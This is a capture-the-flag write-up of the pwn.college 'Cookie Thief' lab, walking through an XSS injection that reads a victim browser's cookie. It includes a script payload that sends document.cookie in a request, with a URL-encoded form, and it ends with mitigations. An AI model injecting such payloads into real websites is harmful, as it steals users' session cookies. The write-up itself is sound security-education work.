# Cookie Thief

## Overview

Cookie Thief is a pwn.college web security challenge that demonstrates how Cross-Site Scripting (XSS) can be used to expose cookies belonging to another browser session.

The challenge explores how injected JavaScript executes in the context of a vulnerable website and how a victim's browser may unintentionally disclose JavaScript-readable cookie data.

## Challenge Objectives

- Understand how the Cookie Thief challenge works.
- Confirm JavaScript execution through an XSS vulnerability.
- Understand the difference between the attacker's browser session and the victim's browser session.
- Demonstrate how an exposed cookie can be transmitted through an HTTP request.
- Understand the security implications of improperly protected cookies.

## Lab Environment

- **Platform:** pwn.college
- **Challenge:** Cookie Thief
- **Category:** Cross-Site Scripting (XSS)
- **Operating System:** Parrot OS
- **Browser:** Chromium

## Walkthrough

### 1. Starting the Challenge Server

Started the challenge application using:

```bash
/challenge/server
```

The application became available at:

```text
https://challenge.internal
```

### 2. Confirming JavaScript Execution

Tested the message input with a simple JavaScript payload:

```html
<script>alert(1)</script>
```

The browser displayed an alert, confirming that the injected JavaScript executed successfully.

### 3. Understanding the Victim Browser

The challenge provided a victim simulator:

```bash
/challenge/victim
```

The simulator uses a separate browser session and visits the supplied challenge URL.

This is important because the victim's session contains its own cookie, which is not automatically available in the attacker's browser.

### 4. Demonstrating Cookie Exposure

The following JavaScript payload was used:

```html
<script>fetch('/?cookie='+document.cookie)</script>
```

**Payload breakdown:**

- `<script>` executes JavaScript in the browser.
- `document.cookie` reads cookies accessible to JavaScript.
- `fetch()` sends an HTTP request.
- `/?cookie=` attaches the cookie value as a query parameter to the request.

The victim simulator was then used to visit the crafted URL:

```bash
/challenge/victim 'https://challenge.internal/?msg=%3Cscript%3Efetch%28%27%2F%3Fcookie%3D%27%2Bdocument.cookie%29%3C%2Fscript%3E'
```

The server logs confirmed that the victim browser made a request containing the readable cookie.

**Security note:** The captured challenge flag has been excluded from this public documentation and screenshots.

## Results

- Successfully confirmed JavaScript execution.
- Identified the separation between attacker and victim browser sessions.
- Demonstrated access to a JavaScript-readable cookie.
- Verified the resulting HTTP request in the challenge server logs.

## Security Concepts Learned

- **Cross-Site Scripting (XSS):** Injected JavaScript executes in a website's browser context.
- **document.cookie:** JavaScript interface for accessing cookies available to scripts.
- **Victim simulation:** Demonstrates how another browser session interacts with the vulnerable application.
- **HttpOnly:** Prevents JavaScript from directly reading protected cookies, but does not eliminate the impact of XSS.

## Mitigation

- Apply context-aware output encoding.
- Sanitize user-supplied HTML where HTML input is intentionally supported.
- Set sensitive cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
- Implement a restrictive Content Security Policy (CSP).
- Never rely on cookie attributes as a replacement for fixing XSS vulnerabilities.

## Evidence

Screenshots are stored in the `screenshots/` directory.

| Screenshot | Description |
|---|---|
| `01-xss-execution.png` | JavaScript execution confirmation |
| `02-cookie-payload.png` | Cookie payload testing |
| `03-victim-execution.png` | Victim simulator execution |
| `04-cookie-captured.png` | Server log showing the cookie request |

## Conclusion

The Cookie Thief challenge demonstrated how an XSS vulnerability can expose sensitive browser data when cookies are accessible to JavaScript.

It reinforced the importance of secure output handling, proper cookie configuration, and protecting users against client-side injection attacks.
